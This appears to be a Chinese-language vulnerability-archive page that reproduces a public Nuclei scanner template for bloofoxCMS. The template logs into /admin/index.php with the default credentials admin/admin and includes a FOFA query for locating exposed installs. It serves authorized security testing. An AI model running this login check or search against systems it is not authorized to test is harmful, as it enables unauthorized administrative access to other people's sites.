---
title: 'bloofoxcms-default-login: bloofoxCMS - Default Login'
cve: ''
severity: 高危
type: ''
vendor: bloofox
product: bloofoxCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/bloofoxcms-default-login.yaml
biupoc_url: https://poc.biu.life/ti/7d3sprwsz8MPTApeX1w4OHDd-7efknpDCnMcdCEi0vvZMeRryqx9dYxYXFUvAtP90f_PEXQRSj4kxEhZgaE1Y9A
references:
- https://demo.bloofox.com/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/bloofoxcms-default-login.yaml
- https://www.bloofox.com/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2023/CVE-2023-34751.yaml
- https://www.bloofox.com/change_log.24.html
- https://www.bloofox.com/news.73.html
- https://github.com/alexlang24/bloofoxCMS/issues/13
- https://www.exploit-db.com/exploits/39030
- https://scanrepeat.com/vulnerability-database/bloofoxcms-cross-site-request-forgery
---

# bloofoxcms-default-login: bloofoxCMS - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7d3sprwsz8MPTApeX1w4OHDd-7efknpDCnMcdCEi0vvZMeRryqx9dYxYXFUvAtP90f_PEXQRSj4kxEhZgaE1Y9A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：bloofoxCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

bloofoxCMS contains default credentials. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: bloofoxcms-default-login

info:
  name: bloofoxCMS - Default Login
  author: theamanrawat
  severity: high
  description: |
    bloofoxCMS contains default credentials. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://www.bloofox.com/automated_setup.113.html
    - https://www.bloofox.com
  classification:
    cpe: cpe:2.3:a:bloofox:bloofoxcms:*:*:*:*:*:*:*:*
  metadata:
    verified: "true"
    max-request: 1
    vendor: bloofox
    product: bloofoxcms
    fofa-query: "Powered by bloofoxCMS"
  tags: bloofox,cms,default-login,vuln

http:
  - raw:
      - |
        POST /admin/index.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}&action=login

    attack: pitchfork
    payloads:
      username:
        - "admin"
      password:
        - "admin"
    redirects: true
    max-redirects: 2
    matchers:
      - type: dsl
        dsl:
          - contains(body, 'bloofoxCMS Admincenter')
          - status_code == 200
        condition: and
# digest: 490a0046304402203b4335c4837d3196de2c8b4097e87c046ebe31d4d618b6c160f3ef220025515602203e85f611646bfd728b450a036d0cf4c25e40b363e1db74769e0563a8d6a6e5e6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bloofoxcms-default-login-bloofoxcms-default-login.yaml`](../../pocs/2025/2025_bloofoxcms-default-login-bloofoxcms-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/bloofoxcms-default-login.yaml
- https://demo.bloofox.com/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/bloofoxcms-default-login.yaml
- https://www.bloofox.com/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2023/CVE-2023-34751.yaml
- https://www.bloofox.com/change_log.24.html
- https://www.bloofox.com/news.73.html
- https://github.com/alexlang24/bloofoxCMS/issues/13
- https://www.exploit-db.com/exploits/39030
- https://scanrepeat.com/vulnerability-database/bloofoxcms-cross-site-request-forgery
